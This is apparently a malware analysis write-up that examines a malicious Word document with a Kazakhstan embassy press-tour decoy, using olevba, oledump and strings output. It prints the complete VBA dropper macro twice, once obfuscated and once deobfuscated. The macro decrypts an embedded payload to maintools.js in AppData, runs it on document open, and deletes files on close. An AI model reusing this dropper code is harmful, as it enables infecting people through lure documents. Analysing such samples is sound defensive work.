# Obfuscated

```
┌──(kali㉿kali)-[~]
└─$ cd Downloads 
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/Downloads]
└─$ file ./49b367ac261a722a7c2bbbc328c32545
./49b367ac261a722a7c2bbbc328c32545: Composite Document File V2 Document, Little Endian, Os: Windows, Version 6.1, Code page: 1252, Author: user, Template: Normal.dotm, Last Saved By: John, Revision Number: 11, Name of Creating Application: Microsoft Office Word, Total Editing Time: 08:00, Create Time/Date: Fri Nov 25 19:04:00 2016, Last Saved Time/Date: Fri Nov 25 20:04:00 2016, Number of Pages: 1, Number of Words: 320, Number of Characters: 1828, Security: 0
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/Downloads]
└─$ olevba ./49b367ac261a722a7c2bbbc328c32545
olevba 0.60.1 on Python 3.11.9 - http://decalage.info/python/oletools
===============================================================================
FILE: ./49b367ac261a722a7c2bbbc328c32545
Type: OLE
-------------------------------------------------------------------------------
VBA MACRO ThisDocument.cls 
in file: ./49b367ac261a722a7c2bbbc328c32545 - OLE stream: 'Macros/VBA/ThisDocument'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
(empty macro)
-------------------------------------------------------------------------------
VBA MACRO Module1.bas 
in file: ./49b367ac261a722a7c2bbbc328c32545 - OLE stream: 'Macros/VBA/Module1'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
Public OBKHLrC3vEDjVL As String
Public B8qen2T433Ds1bW As String
Function Q7JOhn5pIl648L6V43V(EjqtNRKMRiVtiQbSblq67() As Byte, M5wI32R3VF2g5B21EK4d As Long) As Boolean
Dim THQNfU76nlSbtJ5nX8LY6 As Byte
THQNfU76nlSbtJ5nX8LY6 = 45
For i = 0 To M5wI32R3VF2g5B21EK4d - 1
EjqtNRKMRiVtiQbSblq67(i) = EjqtNRKMRiVtiQbSblq67(i) Xor THQNfU76nlSbtJ5nX8LY6
THQNfU76nlSbtJ5nX8LY6 = ((THQNfU76nlSbtJ5nX8LY6 Xor 99) Xor (i Mod 254))
Next i
Q7JOhn5pIl648L6V43V = True
End Function
Sub AutoClose()
On Error Resume Next
Kill OBKHLrC3vEDjVL
On Error Resume Next
Set R7Ks7ug4hRR2weOy7 = CreateObject("Scripting.FileSystemObject")
R7Ks7ug4hRR2weOy7.DeleteFile B8qen2T433Ds1bW & "\*.*", True
Set R7Ks7ug4hRR2weOy7 = Nothing
End Sub
Sub AutoOpen()
On Error GoTo MnOWqnnpKXfRO
Dim NEnrKxf8l511
Dim N18Eoi6OG6T2rNoVl41W As Long
Dim M5wI32R3VF2g5B21EK4d As Long
N18Eoi6OG6T2rNoVl41W = FileLen(ActiveDocument.FullName)
NEnrKxf8l511 = FreeFile
Open (ActiveDocument.FullName) For Binary As #NEnrKxf8l511
Dim E2kvpmR17SI() As Byte
ReDim E2kvpmR17SI(N18Eoi6OG6T2rNoVl41W)
Get #NEnrKxf8l511, 1, E2kvpmR17SI
Dim KqG31PcgwTc2oL47hjd7Oi As String
KqG31PcgwTc2oL47hjd7Oi = StrConv(E2kvpmR17SI, vbUnicode)
Dim N34rtRBIU3yJO2cmMVu, I4j833DS5SFd34L3gwYQD
Dim VUy5oj112fLw51h6S
Set VUy5oj112fLw51h6S = CreateObject("vbscript.regexp")
VUy5oj112fLw51h6S.Pattern = "MxOH8pcrlepD3SRfF5ffVTy86Xe41L2qLnqTd5d5R7Iq87mWGES55fswgG84hIRdX74dlb1SiFOkR1Hh"
Set I4j833DS5SFd34L3gwYQD = VUy5oj112fLw51h6S.Execute(KqG31PcgwTc2oL47hjd7Oi)
Dim Y5t4Ul7o385qK4YDhr
If I4j833DS5SFd34L3gwYQD.Count = 0 Then
GoTo MnOWqnnpKXfRO
End If
For Each N34rtRBIU3yJO2cmMVu In I4j833DS5SFd34L3gwYQD
Y5t4Ul7o385qK4YDhr = N34rtRBIU3yJO2cmMVu.FirstIndex
Exit For
Next
Dim Wk4o3X7x1134j() As Byte
Dim KDXl18qY4rcT As Long
KDXl18qY4rcT = 16827
ReDim Wk4o3X7x1134j(KDXl18qY4rcT)
Get #NEnrKxf8l511, Y5t4Ul7o385qK4YDhr + 81, Wk4o3X7x1134j
If Not Q7JOhn5pIl648L6V43V(Wk4o3X7x1134j(), KDXl18qY4rcT + 1) Then
GoTo MnOWqnnpKXfRO
End If
B8qen2T433Ds1bW = Environ("appdata") & "\Microsoft\Windows"
Set R7Ks7ug4hRR2weOy7 = CreateObject("Scripting.FileSystemObject")
If Not R7Ks7ug4hRR2weOy7.FolderExists(B8qen2T433Ds1bW) Then
B8qen2T433Ds1bW = Environ("appdata")
End If
Set R7Ks7ug4hRR2weOy7 = Nothing
Dim K764B5Ph46Vh
K764B5Ph46Vh = FreeFile
OBKHLrC3vEDjVL = B8qen2T433Ds1bW & "\" & "maintools.js"
Open (OBKHLrC3vEDjVL) For Binary As #K764B5Ph46Vh
Put #K764B5Ph46Vh, 1, Wk4o3X7x1134j
Close #K764B5Ph46Vh
Erase Wk4o3X7x1134j
Set R66BpJMgxXBo2h = CreateObject("WScript.Shell")
R66BpJMgxXBo2h.Run """" + OBKHLrC3vEDjVL + """" + " EzZETcSXyKAdF_e5I2i1"
ActiveDocument.Save
Exit Sub
MnOWqnnpKXfRO:
Close #K764B5Ph46Vh
ActiveDocument.Save
End Sub








+----------+--------------------+---------------------------------------------+
|Type      |Keyword             |Description                                  |
+----------+--------------------+---------------------------------------------+
|AutoExec  |AutoOpen            |Runs when the Word document is opened        |
|AutoExec  |AutoClose           |Runs when the Word document is closed        |
|Suspicious|Environ             |May read system environment variables        |
|Suspicious|Open                |May open a file                              |
|Suspicious|Put                 |May write to a file (if combined with Open)  |
|Suspicious|Binary              |May read or write a binary file (if combined |
|          |                    |with Open)                                   |
|Suspicious|Kill                |May delete a file                            |
|Suspicious|Shell               |May run an executable file or a system       |
|          |                    |command                                      |
|Suspicious|WScript.Shell       |May run an executable file or a system       |
|          |                    |command                                      |
|Suspicious|Run                 |May run an executable file or a system       |
|          |                    |command                                      |
|Suspicious|CreateObject        |May create an OLE object                     |
|Suspicious|Windows             |May enumerate application windows (if        |
|          |                    |combined with Shell.Application object)      |
|Suspicious|Xor                 |May attempt to obfuscate specific strings    |
|          |                    |(use option --deobf to deobfuscate)          |
|Suspicious|Base64 Strings      |Base64-encoded strings were detected, may be |
|          |                    |used to obfuscate strings (option --decode to|
|          |                    |see all)                                     |
|IOC       |maintools.js        |Executable file name                         |
+----------+--------------------+---------------------------------------------+

                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/Downloads]
└─$ python c38-xlm-macros/oledump.py ./49b367ac261a722a7c2bbbc328c32545 
  1:       114 '\x01CompObj'
  2:       284 '\x05DocumentSummaryInformation'
  3:       392 '\x05SummaryInformation'
  4:      8017 '1Table'
  5:      4096 'Data'
  6:       483 'Macros/PROJECT'
  7:        65 'Macros/PROJECTwm'
  8: M    7117 'Macros/VBA/Module1'
  9: m    1104 'Macros/VBA/ThisDocument'
 10:      3467 'Macros/VBA/_VBA_PROJECT'
 11:      2964 'Macros/VBA/__SRP_0'
 12:       195 'Macros/VBA/__SRP_1'
 13:      2717 'Macros/VBA/__SRP_2'
 14:       290 'Macros/VBA/__SRP_3'
 15:       565 'Macros/VBA/dir'
 16:        76 'ObjectPool/_1541577328/\x01CompObj'
 17: O   20301 'ObjectPool/_1541577328/\x01Ole10Native'
 18:      5000 'ObjectPool/_1541577328/\x03EPRINT'
 19:         6 'ObjectPool/_1541577328/\x03ObjInfo'
 20:    133755 'WordDocument'
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/Downloads]
└─$ 
```

```vba
Public payload_filepath As String
Public appdata_path As String

Function encrypt(encrypted_data() As Byte, encrypted_data_size As Long) As Boolean
    Dim encryption_key As Byte
    encryption_key = 45
    For i = 0 To encrypted_data_size - 1
        encrypted_data(i) = encrypted_data(i) Xor encryption_key
        encryption_key = ((encryption_key Xor 99) Xor (i Mod 254))
    Next i
    encrypt = True
End Function

Sub AutoClose()
    On Error Resume Next
    Kill payload_filepath
    On Error Resume Next
    Set filesystem_object = CreateObject("Scripting.FileSystemObject")
    filesystem_object.DeleteFile appdata_path & "\*.*", True
    Set filesystem_object = Nothing
End Sub

Sub AutoOpen()
    On Error GoTo handle_error
    Dim file_descriptor
    Dim document_size As Long
    Dim encrypted_data_size As Long
    document_size = FileLen(ActiveDocument.FullName)
    file_descriptor = FreeFile
    Open (ActiveDocument.FullName) For Binary As #file_descriptor
    Dim data_byte_table() As Byte
    ReDim data_byte_table(document_size)
    Get #file_descriptor, 1, data_byte_table
    Dim data_string_table As String
    data_string_table = StrConv(data_byte_table, vbUnicode)
    Dim regex_match, regex_matches
    Dim regex_object
    Set regex_object = CreateObject("vbscript.regexp")
    regex_object.Pattern = "MxOH8pcrlepD3SRfF5ffVTy86Xe41L2qLnqTd5d5R7Iq87mWGES55fswgG84hIRdX74dlb1SiFOkR1Hh"
    Set regex_matches = regex_object.Execute(data_string_table)
    Dim match_position
    If regex_matches.Count = 0 Then
        GoTo handle_error
    End If
    For Each regex_match In regex_matches
        match_position = regex_match.FirstIndex
    Exit For
    Next
    Dim encrypted_byte_table() As Byte
    Dim encrypted_byte_table_size As Long
    encrypted_byte_table_size = 16827
    ReDim encrypted_byte_table(encrypted_byte_table_size)
    Get #file_descriptor, match_position + 81, encrypted_byte_table
    If Not encrypt(encrypted_byte_table(), encrypted_byte_table_size + 1) Then
        GoTo handle_error
    End If
    appdata_path = Environ("appdata") & "\Microsoft\Windows"
    Set filesystem_object = CreateObject("Scripting.FileSystemObject")
    If Not filesystem_object.FolderExists(appdata_path) Then
        appdata_path = Environ("appdata")
    End If
    Set filesystem_object = Nothing
    Dim payload_file_descriptor
    payload_file_descriptor = FreeFile
    payload_filepath = appdata_path & "\" & "maintools.js"
    Open (payload_filepath) For Binary As #payload_file_descriptor
    Put #payload_file_descriptor, 1, encrypted_byte_table
    Close #payload_file_descriptor
    Erase encrypted_byte_table
    Set shell_object = CreateObject("WScript.Shell")
    shell_object.Run """" + payload_filepath + """" + " EzZETcSXyKAdF_e5I2i1"
    ActiveDocument.Save
    Exit Sub
    handle_error:
    Close #payload_file_descriptor
    ActiveDocument.Save
End Sub
```

```
┌──(kali㉿kali)-[~/Downloads]
└─$ strings -9 ./49b367ac261a722a7c2bbbc328c32545                 
                  
        Embassy of the republic of 
              Kazakhstan Helsinki
_____________________________________________________________________________________                                                                                 
fi                                                                               
Press tour to Finland program:
Wednesday 7th December 
Arrival and check in at Hotel Scandic Grand Marina (tbc) 
               16:40                    Meet your coordinator and interpreter at the hotel lobby 
               17:00-20:00                    Welcoming party at the Department for Communications of the Ministry for Foreign Affairs 
Thursday 8th December 
08.30                         Meet your coordinator and interpreter at the hotel lobby 
09:00-09:30             Meeting with Undersecretary of Ministry for Economic Affairs, Mr. Petri Peltonen 
09:45-13:00             Representation of Finnish companies 
13:30-14:00             Lunch with the representatives of the companies (venue tbc) 
14:30-16:30             Visit to Tikkurila headquarters and factory 
16:30-17:00             Free time 
17:00-18:45             Evening programme 
19:00-21:00             Dinner with representatives of the Embassy of Kazakhstan in Helsinki 
Friday 9th December 
08:30                          
Meet your coordinator and interpreter at the hotel lobby 
09:00-09:30             Meeting with the Minister for Foreign Trade and Development, Mr. Kai Mykk
12:00-13:00             Lunch with Finnish journalists 
13:15-15:00             Visit to a Finnish school/ Angry birds presentation/ presentation on Finnish education innovations/ other subjects preferred 
Departure to the Helsinki-Vantaa Airport 
 EMBED Package  
m)Qdglh$O[
:sU>3sr()P
I6Q6JhLP|}
lq"_84H/E
IrJ8N=sBn
2*QN192=A
OKpas4qV7
F(4'X1|Mr
\+vi]1xKa
)xL[zd?9G
5MT6u%19N
OLE Package
Normal.dotm
Microsoft Office Wor
picture.jpg
C:\Users\John\Pictures\picture.jpg
C:\Users\John\AppData\Local\Temp\picture.jpg
MxOH8pcrlepD3SRfF5ffVTy86Xe41L2qLnqTd5d5R7Iq87mWGES55fswgG84hIRdX74dlb1SiFOkR1HhY<U6[+^iZ0Ut
v<O9H<K1D<G9@<C
$KiBxYqCy
4U.OwLnmo
;NzMcnAHHl^
JQBMoWLNoTI]
u H+H/a4N1
ge_'z)K$g!B&b-\
=FNYLw)o=ZAOVJr`L@raI{.oF
{Y_X"EY@,vS@
_cOKNcGjHDfk
E&`.ddl<I
eWQV*~`U*
A\{FubtDqnt
L'D;I#FOAojwgHTh]X
EgqnHzQta
haGBEnCAO
b/Y?E:k0\2y
WnHcxlW_pzooT|
w1{Yc(E!Y%h,
c_oXm]oAu
-K.]QU.DR@en~hyaZIAnZygY
dPyQn'C3U
c{A@gHEbIkz
U.D8\ac$g
/CMfG_)iGWEaf
{}tfpm,U5ioEZfH~ Z{OXk^^S`
jLUF~U|O[jD{mLd
F{eLYpAwd
DE5FVMbcM
}WLxc}\{@f
2@%jX@>c>
(\!CL~4}8\B
r^KVUYbjh}lhLzSJj@aVcYC}CUFXVO|cJcIAM
CcmcndjIKyU
yOhbco_{IMt
l]n{w[diz
LB}l~eeirOkn_
z{*}CO_aGlTnY
EzMd\ix|d^
SUFkK_ozsH|msxYZT
y@MEcDs{F{z
k7GmOjz't8@
.Mq|l})z4t,K
E/v-Z-G!]
wB@YacQJ/
tH5ym_.MXEtb^
MNutf|ELUs
{`tN4lq[S
)^/jSOeZe
LHzkEgwKPZp]\ul
}jZ@r_`\DXzG
'zV}8]g}@
GjAu{Lv^awZAK
FUmUf|j{RzV
TB{gQhMZqe0
B}YHqhpa#@dg|FL\
CX0OPJeeC
Nzc}x[@HwY]FI
Z-O2T<A>Y6[Wl%
\fY4vCi=hCt+J,\tTJ
czJKUNcfK
5V;k;O8hImAW
_K2Y{@VmW^Geu
GCfGuch\`GmcObDFv
zIC*u-]!w<
A@\abBGvn{4[{W7_}Ej
mOlEyKQ{AgKneFNz@iq
~koAa1GTkt]kO
dufri2t6`1lmK
5xzZ=[Z^FGlH2eukV|j].Ica!Ydam`Xy!k
DFAO~fuwJiz
g3gx\XeI]qt>_p|ivRxizYf]i`u]Y{h{O
`yE]d_N@CT_dHk
MUYmIGvamAQUC_s
X>h?\xA3a
dMYcv>XFHkJHZNF1
meFg"H~Fha}^Q
B:n>F&u1K$A*
7J-L=Hhfo\
c>z7L ]$WzTxbldNGbbu
omsimYMBCD%
O{dCOsNjEL
Bo%`kU&Zoh`YB
fYsF3{5UHxIy.
$uZ@{`_dLn
dQ`H\E|TGW^
.USB/n w.@
F!`:O*h5x
A{B~Y@QG^Fw
hKHT/yF{*
-c\gDtzKxU@l
iEk|fxc^JNsTaZYJ|U
v5BkB:D8c
{"@#aE~#i^a0f>j
~At"J@^Ac;JtY>v@L0o.cWX4
w{SN"^QI_ycj=YeYEO
CV\[io|sUVjleICl{zH\X``
j.n*{#{w`5
nNGy7YZE%
*~yYolGKb_gMJ@@a@Y_zBflA
zwESKSiB`|j^zPW]u
y3L=]"~sG
"]6b_H4bGG[k]
GURzdn7bPcc
'O7b(WMf/u
Vtt^FvUzOjx
anODCbbyG^D
\?t"F&d a
gkZBl:eeom]BTzGg
ZxGH,eBN%
-n&`stk[7\
xbG=~ O;G
~Whd|9\LNTn+gyH9jk
@{cw~J@Z{gYkZK
yofTE^ELaUzt]
kjhpuuL)b
KT,GR{ohTIA`AI'wKF~aE
Z9u!X4c?u"
G:e7u;{SkP[O
=FSiIz't-as
PbfG]}P@_ZBZ
R^`lpy@AVosC
EHirM|G^@K
'u,m:u/}&^.u(Y%N(
=t{Gt`pKQw6
6~fD6BTf+`RJ~|a\^uXz&X
{OANAEY[dNCrB
YzU;kxf*||y9b
t#`$_$YZ\8z
zljet@7E`xe~VfVIxuq
eo}H@HiVW
g\IwOOX@Yav
T:c=j%BHg@zdXx|d@o
@K\MW_`O{
 F2f~c,Z9N
3UiOn}SuP
UBU@SDSd^k{tQKcAt
ysnneHVEK]mI
>yP}1U"y.d
peJN_vbEP{1
LgI|xvcz.
LJBaPcMY~JF
XjT]HU|~G}G[q
f'\"m;~9FLfMV
NUMBLzjz/x^[ i|Z^iM
oGtAUijBl_[
PEkK}ipa\\-}Df k^n>ijkuHRz`C\
c{Q@O`NIDj\
[KriMhiz7}hMx]SUZ
ATOClD$|'d
uhBvtmJf}Z
tgenST'WFN
{h^hzECygr
tO{up~"J`[NE
`XuBA{T^CZI\U^z
AO[I`AcLG5}iNg
1IOIPITH$jrT
l^NfMc\FJn|{
x0n3HvDfJlk
{X0jsf5FybR|Ei[tCDMOF]X^P
~zJPjtKB\
IyFaHdU0h)|VcEAd
oDTNw`Lc]
FNxZUIngR}G
y H?c/kR@]@$G
F<Lme9ieKd
A@Nb|]uehAKNN
OEmfnVVUg}l[EBHKS[ZF
ahj9FKu<huZUtSjW
JEn]cpZ@UJImDU^
1{WFtMexc[~xh|}
B\O'c n yRx;{
\@l~|f6oBEl~@n{I6ovThXRM{@^
|Gugc`BR}S]exPcOArjrolGdDZLF}|}
Kh%f*CPiE
4G[bGj~IgC0xxVP
EaYVan[UKf^xN
j9b=_:@4ZI
GTvMHz=~vzfBv[EaZZ
{dzgaZsF]mc_
IwA'D/D _
TEdgaXwc@
YZ|kskMIGk\Dc[O
FLBBI[GpMU]nu\g_x
I#^/E?I}c~
eh7e3jGcJrNCiP5w2DiW42Q57dDOC47l41L68Eecsy8sVpno3ufOUccSYMo61NSyFfY614Kox5Y3mqy1EQU6oQhj54Ftc2sYCqx4ioTU3gTEmmJ1WM88B47v1bGm35216J66K64Io61T3ss1tOcMsQ27R5jqClo2Uc2cKdY5iY66ttyphh52wTBIkdyYjM1871lM868o1h8KPhIRQXWsIqM4MGO8y2RJX7SrvI8X1u763F2DB4flCO4I7863XOHt3xIwwk155qy78OUi6KeskdYj6N73R2Fx3Y6KL2VgljPiV1MIK4q3L6gvCbC1iVLY3BjM6CBrHT245173V2s4BQC7qj5nCbx2Gp4h17Ng3Yd2k1tQPHFniSGWBW2gg1T8kMNj7D65487e4xJlqXoW8bRSr3fd88n8n4OPMEv5vdUc23pKN5RjK6U3H3CHu6oU2wkDDshX6s6UI6CR686QYbPew5KRyRiG6bys8y5Hd1OYqr7OU6Qi5OGS4jj2tymc1EncXb2pSLX7558HY2IJNpbQpe87eJKWPtYCOu2Hq1Q1LHy7Y2yf258Vt8Kg2w31QJ21LwiqioKk4uStsul3Y77F6n1x11r1RwF1MI3xv2v64rW7IKI2w65g74F3pCHc58MJ3fydL1Y377ix48KSO75d2X8nKFSS1hlje5E45OJ4t22v7cT66M8Gu4M7e8QqO63cq4WJ34K216Kw1WkRjw4D63v8W48XD6YNv28kn3tDSGrWH6Bq1h5283PJJt1D2ON6m3Y7254iRwBWLu7C2lFilj5N2vkqbs33GS7HvDf6718WID3EnuT22cRfgjL8Dxo42C6ypnsOqM7pCEDLxXeGq2U5v4BD3725vO61OY1lx47jjv5rGnmIpPNYFjtO257YTy75118R67s7qE64DyL7Ev64M531Ex8clFkjf64qweW6nubC5lV61EN7GdNMCeNPVd4onJl12ym6131K1irHGXfGQu7d22y774SO8tR8Y8xcusrl22J1nxu2sT31Qc526mF777Vr5HE5MB14H6EIMRV272LwP3Yx6RGnUyo3pUR3wmdHh14fM5i252x86v8FFUXMxn54mt2Hlxc56eTc812355fv27cMkLKV2uImKK7Fi8i3fyPsq55JEVoqD31RQv8wITxTRSwnSK86KR1X1VwsgM6XBc66tTnuMsR7FQ1132XuRHQH5VQ5g25P7NKgd2V4GiGw4H6q4g4m2KFUs2ynj3F51GNScx7fKdVt1111dc2c8dk2QNOcCD5kQx3b21T63lSRxNSBuum3668xFb5q388npgp1orNO4gI847ojlsuYkfVTGqW7NMJPq37V171IJs5S7PpLpfxQJ7Ry1eu8kjsLLThdQdmB8JE1q2J5YHFou7Cj568Ds7fTUOrd5M421iUKrq3Vpt75qgo85u4MbU32BMGkS5O45p63NF2e2tfJK8hWv1OQ4KJ5D2TQ122GQ6566RqO1QE86R1g8Bxym7vHF6J44uMC8cB8B4OL2ngC5yvN1POpv1m5qol1N6vQF572v7nBNjBUOT6S3432bCPr4k1BlC8226J2iQklbRJu2F3bGegrNTm4N6Dj5rh6dNNMS2Pd5ERREJF5Vk5BY5LYUStVlugJ8mL7tLjx4O2BM3Eg265Y5UlTuX72ISS7vfMq7S87K5H1dj2l3yCc45yE635ShvvB8go7c52Oc5u4x52u75j1QK6g6Po8o38K2umldNgN28FfDuUG7tD8RjP6gQ5p8582DR38YqmO2XX2L1f3RbXV6MC5JP136Nwh78i4454tRES2N7W472k4vSLuXe3LJ37jiNss531EUG7qF3Gg4tm8js24by8S6r13snq8MxHl6Ije57tSJis8CoIyy8tiu2e88klnDFsd1W4p6O4v556C5N3OyF528S3IeEc73o76Klo6m8PI6u1848xjy783Km17d7jYeX1CL4YDbp8lO22uqb8Q4VBIuNOojofr1kN7gXvP1tytmBt2X3qMDp4VOuCq5G7y3Xx4m4ON37c1RUx7RcLMs14Ext5hTflxIl6Qw7xEgxFcb1CuR3Oo1v8dpGWLR17P6DXLLqpq12lw2S85c37UH1RLQ1Hub53Q5pv845kSOdGLUo53srQ2duo4c1CfPNN2Fq7Yio35K4PSdjS6PYhKjk35Wvvs7BC5w7cy2F1JOcOTT1128p4oyquIP2vjY8p1Kll6XyG5nSHKoH53qHec4Y6gG4cs2y2bF18esk68n74Cj4kL33jjBGJJ76o1Fi3c76JEv6Qjb8Koohf28X1qBC2D6wwp2Ms3C2s3UJELRg5w3Qv4umOtc3hd5738I7Fbh2J55k31XovvVJJ38OvXmD81Dku48WBIt1vhrsk2cq52TYrmGTwNlI7JuQ8rBMI1VIG7CD52oQ7T3pj3ektUJu67r65D1denIqm4S7474F2EKOL542bv16V7kHndqdC4sQqukqH25W56Li1Fy4dDF4INl5M18I2HMRgGQ4J4QHjN2EU84F3443gImgQ12Q4QKMJcHb8Gw5I6Y8KK85OSPd28ssxP2fCN6cFoMXgd2j3LlFQOR1BRkJhvfmBSLtS454duf26R8NSf33m74Cype6QNtmxIX7UY2qB44gIu388jd7C5frWgn3o4uFD2ofssd8qE4I82n43D8Y477hoOMd7cFg7VCT3ysf7CC7thN8Ud3RJsQw5LV8D2s1HDOn6OgK6xb4cVMgWJc1B3ifqpi6U2IdfBtyGqCndF2nYC7XEXS3x1R8peWF1I3d7q2HgjG2w6WPpyJThu8sQML4XPh7HW8F2tJuM7M4dp11351YR5lY5pc3y6UjbxH566N84Pqt2xpeXGtjNE6JK1IL2Q1o7wrkF2ky68Bqj485f81B8xtIvykr672IuNEidX6vyY3Kdqq37P78R1F3E3jKT56bUMm4b54UOe4Y1e4N2hk2y5Quy12V2x266k63T4I3r4365723vNBF18OmJuNFwnq65K11vHM75Mi2s3t3smQUk23QEPGCf8MdDCRxO1nO12672cE5up1E8H5O263MIKxgXdqp3Ui23NUwov1LPhC,
5BFA-101@B-BDE5
M 14 .0 Ob
Scripting.FileSystemObject$
vbscript.regexp
MxOH8pcrlepD3SRfF5ffVTy86Xe41L2qLnqTd5d5R7Iq87mWGES55fswgG84hIRdX74dlb1SiFOkR1Hh 
\Microsoft\Windows
Scripting.FileSystemObject$
maintools.js
WScript.Shell
 EzZETcSXyKAdF_e5I2i1
s1bW    BFun
SbtJ5nX8HLY6
Sub Auto@Close(
nOWqnnp KXfRO
"@WFreBGS@e
, vbUni0code@
JO2cmMVu@, I4j8
5SFd34L3 gwYQD
1SiFOkR1|Hh
85qK4YDh r
(.C0ount`
rs@tIndex
soft\Win0dows
64B5Ph46|Vh
66BpJMgx`XBo2h
cy.ShellQ
*\CNormalrU
ThisDocument
C:\PROGRA~1\COMMON~1\MICROS~1\VBA\VBA7\VBE7.DLL
C:\Program Files\Microsoft Office\Office14\MSWORD.OLB
C:\Windows\system32\stdole2.tlb
C:\Program Files\Common Files\Microsoft Shared\OFFICE14\MSO.DLL
Q7JOhn5pIl648L6V43V
AutoClose
EjqtNRKMRiVtiQbSblq67
M5wI32R3VF2g5B21EK4dZ
Pre decla
ThisDocument<
_Evaluate
OBKHLrC3vEDjVL)]
B8qen2T433Ds1bWI
Q7JOhn5pIl648L6V43Vq-
EjqtNRKMRiVtiQbSblq67
M5wI32R3VF2g5B21EK4dd
THQNfU76nlSbtJ5nX8LY6
AutoClose
R7Ks7ug4hRR2weOy74K
CreateObject
DeleteFileO
MnOWqnnpKXfRO6
NEnrKxf8l511&
N18Eoi6OG6T2rNoVl41W?
ActiveDocument
E2kvpmR17SI
KqG31PcgwTc2oL47hjd7Oi
StrConvx'
vbUnicode
N34rtRBIU3yJO2cmMVuTb
I4j833DS5SFd34L3gwYQD
VUy5oj112fLw51h6S
Y5t4Ul7o385qK4YDhr
FirstIndex
Wk4o3X7x1134j
KDXl18qY4rcT
FolderExists
K764B5Ph46Vh
R66BpJMgxXBo2h
Documentj
_B_var_StrConv{
_B_var_Environ
_B_var_R7Ks7ug4hRR2weOy7
_B_var_R66BpJMgxXBo2hh
_B_var_i
ID="{00000000-0000-0000-0000-000000000000}"
Document=ThisDocument/&H00000000
Module=Module1
HelpFile=""
Name="Project"
HelpContextID="0"
VersionCompatible32="393222000"
CMG="5654FA5606FA58FE58FE5D035D03"
DPB="ACAE000C007F1D7F1D80E3801D42A6361738ED1769EA18BC9A15E44009DCE3C85A51428E0BFF"
GC="0200AEFA05FB05FB05"
[Host Extender Info]
&H00000001={3832D640-CF90-11CF-8E43-00A0C911005A};VBE;&H00000000
[Workspace]
ThisDocument=0, 0, 0, 0, C
Module1=75, 75, 936, 546, Z
ThisDocument
Microsoft Word 97-2003 Document
MSWordDoc
Word.Document.8
[Content_Types].xml
_rels/.rels
theme/theme/themeManager.xml
theme/theme/theme1.xml
theme/theme/_rels/themeManager.xml.rels
K(M&$R(.1
[Content_Types].xmlPK
_rels/.relsPK
theme/theme/themeManager.xmlPK
theme/theme/theme1.xmlPK
theme/theme/_rels/themeManager.xml.relsPK
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<a:clrMap xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" bg1="lt1" tx1="dk1" bg2="lt2" tx2="dk2" accent1="accent1" accent2="accent2" accent3="accent3" accent4="accent4" accent5="accent5" accent6="accent6" hlink="hlink" folHlink="folHlink"/>
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/Downloads]
└─$ python c38-xlm-macros/oledump.py -s 8 ./49b367ac261a722a7c2bbbc328c32545 
00000000: 01 16 03 00 06 F4 00 00  00 BE 0A 00 00 D8 00 00  ................
00000010: 00 DC 01 00 00 FF FF FF  FF 6F 0B 00 00 A3 14 00  .........o......
00000020: 00 1D 16 00 00 01 00 00  00 01 00 00 00 6B 63 F7  .............kc.
00000030: F5 00 00 FF FF 03 00 00  00 00 00 00 00 B6 00 FF  ................
00000040: FF 01 01 00 00 00 00 FF  FF FF FF 00 00 00 00 FF  ................
00000050: FF 10 00 FF FF 00 00 00  00 00 00 00 00 00 00 00  ................
00000060: 00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  ................
00000070: 00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  ................
00000080: 00 00 00 00 00 00 00 00  00 00 00 10 00 00 00 03  ................
00000090: 00 00 00 05 00 00 00 07  00 00 00 FF FF FF FF FF  ................
000000A0: FF FF FF 01 01 08 00 00  00 FF FF FF FF 78 00 00  .............x..
000000B0: 00 02 00 00 00 00 00 00  00 00 00 00 00 00 00 00  ................
000000C0: 00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  ................
000000D0: 00 00 FF FF 00 00 00 00  4D 45 00 00 FF FF FF FF  ........ME......
000000E0: FF FF 00 00 00 00 FF FF  00 00 00 00 FF FF 01 01  ................
000000F0: 00 00 00 00 DF 00 FF FF  00 00 00 00 FF FF FF FF  ................
00000100: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
00000110: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
00000120: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
00000130: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
00000140: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
00000150: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
00000160: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
00000170: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF 50 00  ..............P.
00000180: 00 00 00 00 3E 0A FF FF  FF FF 00 00 00 00 1A 94  ....>...........
00000190: FF FF FF FF 00 00 00 00  1A 4C FF FF FF FF 00 00  .........L......
000001A0: 00 00 1A 4C FF FF FF FF  00 00 00 00 1A 08 FF FF  ...L............
000001B0: FF FF 00 00 00 00 1A 00  FF FF FF FF 00 00 00 00  ................
000001C0: 1A 08 FF FF FF FF 00 00  00 00 1A 08 FF FF FF FF  ................
000001D0: 00 00 FF FF 01 01 00 00  00 00 00 00 01 00 00 00  ................
000001E0: 00 00 28 00 00 00 01 01  50 08 00 00 FF FF FF FF  ..(.....P.......
000001F0: 30 00 00 00 50 01 00 00  68 03 00 00 00 01 00 00  0...P...h.......
00000200: 98 03 00 00 FF FF FF FF  FF FF FF FF 1D 00 00 00  ................
00000210: 25 00 00 00 FF FF FF FF  00 00 00 00 2B 12 32 02  %...........+.2.
00000220: 00 01 00 00 00 00 00 60  00 00 00 00 FF FF FF FF  .......`........
00000230: FF FF FF FF 00 00 00 00  00 00 00 00 00 00 00 00  ................
00000240: 00 00 00 00 80 06 00 00  38 FF FF FF 2B 00 00 00  ........8...+...
00000250: 00 00 00 00 80 00 00 00  0B 00 FF FF FF FF 00 00  ................
